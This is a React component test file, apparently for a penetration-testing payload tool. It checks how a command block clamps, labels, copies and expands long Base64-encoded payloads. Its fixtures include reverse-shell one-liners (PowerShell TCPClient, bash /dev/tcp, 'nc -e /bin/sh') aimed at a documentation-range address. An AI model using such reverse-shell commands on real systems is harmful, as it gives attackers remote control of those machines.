import { render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { describe, expect, it } from "vitest";
import { encodePs } from "../../../engines/payloads/encodePs";
import { isEncoded } from "../../../engines/payloads/encoded";
import { PayloadCommand } from "../../../features/payloads/PayloadCommand/PayloadCommand";

// Synthetic: an RFC 5737 address in a made-up PowerShell one-liner.
const LONG = encodePs(`$c = New-Object System.Net.Sockets.TCPClient("192.0.2.10",443); ${"$x = 1; ".repeat(30)}`).text;

describe("a long encoded payload (design spec §5.5, Long payloads)", () => {
  it("tells an encoded blob from a readable command, raw or URL-encoded", () => {
    expect(isEncoded(LONG)).toBe(true);
    expect(isEncoded(LONG.replaceAll("+", "%2B").replaceAll("=", "%3D"))).toBe(true);
    expect(isEncoded("bash -c 'bash -i >& /dev/tcp/192.0.2.10/443 0>&1'")).toBe(false);
    expect(isEncoded(encodePs("whoami").text)).toBe(false);
  });

  it("shows 4 lines with the count, and Copy still takes all of it", async () => {
    const user = userEvent.setup();
    render(<PayloadCommand text={LONG} name="Payload" copyLabel="Copy payload" />);
    expect(screen.getByRole("group", { name: "Command: Payload" })).toHaveClass("command-block__text--clamped");
    expect(screen.getByText(`Base64 shortened here: Copy takes all ${LONG.length.toLocaleString("en-US")} characters.`)).toBeInTheDocument();
    await user.click(screen.getByRole("button", { name: "Copy payload" }));
    expect(await navigator.clipboard.readText()).toBe(LONG);
  });

  it("Show all opens it in place", async () => {
    const user = userEvent.setup();
    render(<PayloadCommand text={LONG} name="Payload" />);
    await user.click(screen.getByRole("button", { name: "Show all" }));
    expect(screen.getByRole("group", { name: "Command: Payload" })).not.toHaveClass("command-block__text--clamped");
    expect(screen.queryByText(/Base64 shortened here/)).not.toBeInTheDocument();
  });

  it("a readable command wraps whole", () => {
    render(<PayloadCommand text="nc -e /bin/sh 192.0.2.10 443" name="Payload" />);
    expect(screen.getByRole("group", { name: "Command: Payload" })).not.toHaveClass("command-block__text--clamped");
    expect(screen.queryByRole("button", { name: "Show all" })).not.toBeInTheDocument();
  });
});
